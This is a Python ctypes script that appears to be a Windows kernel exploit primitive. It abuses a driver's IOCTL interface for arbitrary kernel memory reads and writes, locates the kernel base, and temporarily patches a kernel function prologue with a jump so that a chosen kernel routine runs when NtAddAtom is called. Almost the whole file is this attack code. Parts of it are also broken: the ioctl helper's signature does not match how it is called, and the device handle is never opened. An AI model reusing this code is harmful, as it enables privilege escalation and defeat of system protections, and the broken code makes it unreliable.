import ctypes
import ctypes.wintypes as wt
import hashlib
from pathlib import Path


class Gate:
    def __init__(self, handle):
        self.device = handle
        self.owner = kernel32.GetCurrentThreadId()
        self.nt_add_atom = ntdll.NtAddAtom
        self.nt_add_atom.argtypes = [ctypes.c_void_p, wt.ULONG, ctypes.c_void_p]
        self.nt_add_atom.restype = ctypes.c_uint64

    def read(self, address, size):
        buf = bytearray(0x18 + size)
        buf[8:16] = address.to_bytes(8, 'little')
        ioctl(buf, 0x9b0c1ec4)
        return bytes(buf[0x18:])

    def write(self, address, payload):
        if address & 7 or len(payload) != 8:
            raise RuntimeError('Only one aligned eight-byte kernel-write unit')
        buf = bytearray(0x18 + len(payload))
        buf[8:16] = address.to_bytes(8, 'little')
        buf[0x18:] = payload
        ioctl(buf, 0x9b0c1ec8)

    def run(self, target, target_bytes, gate, original, whole):
        if kernel32.GetCurrentThreadId() != self.owner:
            raise RuntimeError('Wrong user thread')
        if self.read(target, len(target_bytes)) != target_bytes:
            raise RuntimeError('Target differs from its on-disk bytes')
        if gate & 7 or self.read(gate, len(whole)) != whole:
            raise RuntimeError('Gate differs from its on-disk bytes')
        delta = target - (gate + 5)
        if not -(1 << 31) <= delta < 1 << 31:
            raise RuntimeError('Gate is beyond rel32 range')
        patch = b'\xe9' + (delta & 0xffffffff).to_bytes(4, 'little') + original[5:8]
        installed = False
        try:
            self.write(gate, patch)
            if self.read(gate, 48) == whole:
                raise RuntimeError('Call gate did not change')
            if self.read(gate, len(whole)) != patch + whole[8:]:
                raise RuntimeError('Gate read-back differs')
            installed = True
            result = self.nt_add_atom(None, 0, None)
            return result
        finally:
            if installed:
                if self.read(gate, 8) != patch:
                    raise RuntimeError('Gate ownership was lost; no blind restore')
                self.write(gate, original)
                if self.read(gate, len(whole)) != whole:
                    raise RuntimeError('Call gate restoration failed')
                if self.read(target, len(target_bytes)) != target_bytes:
                    raise RuntimeError('Target mutated during the call')
                report('PROLOGUE_RESTORED')


kernel32 = ctypes.WinDLL('kernel32', use_last_error=True)
ntdll = ctypes.WinDLL('ntdll')
kernel32.CreateFileW.restype = wt.HANDLE
kernel32.CreateFileW.argtypes = [ctypes.c_wchar_p, wt.DWORD, wt.DWORD,
                                ctypes.c_void_p, wt.DWORD, wt.DWORD, wt.HANDLE]
kernel32.DeviceIoControl.argtypes = [wt.HANDLE, wt.DWORD, ctypes.c_void_p, wt.DWORD,
                                    ctypes.c_void_p, wt.DWORD, ctypes.POINTER(wt.DWORD),
                                    ctypes.c_void_p]
psapi = ctypes.WinDLL('psapi')
psapi.EnumDeviceDrivers.argtypes = [ctypes.c_void_p, wt.DWORD, ctypes.POINTER(wt.DWORD)]
needed = wt.DWORD()
if not psapi.EnumDeviceDrivers(None, 0, ctypes.byref(needed)):
    raise ctypes.WinError(ctypes.get_last_error())
modules = (ctypes.c_void_p * (needed.value // 8))()
if not psapi.EnumDeviceDrivers(modules, needed, ctypes.byref(needed)):
    raise ctypes.WinError(ctypes.get_last_error())
base = modules[0]


def ioctl(buf):
    raw = (ctypes.c_char * len(buf)).from_buffer_copy(bytes(buf))
    returned = wt.DWORD()
    if not kernel32.DeviceIoControl(handle, 0, raw, len(raw), raw, len(raw),
                                   ctypes.byref(returned), None):
        raise ctypes.WinError(ctypes.get_last_error())


def report(text):
    Path(r'C:\Windows\Temp\refined-minimal-call-progress.log').open('a').write(text + '\n')
    report.messages.append(text)


report.messages = []
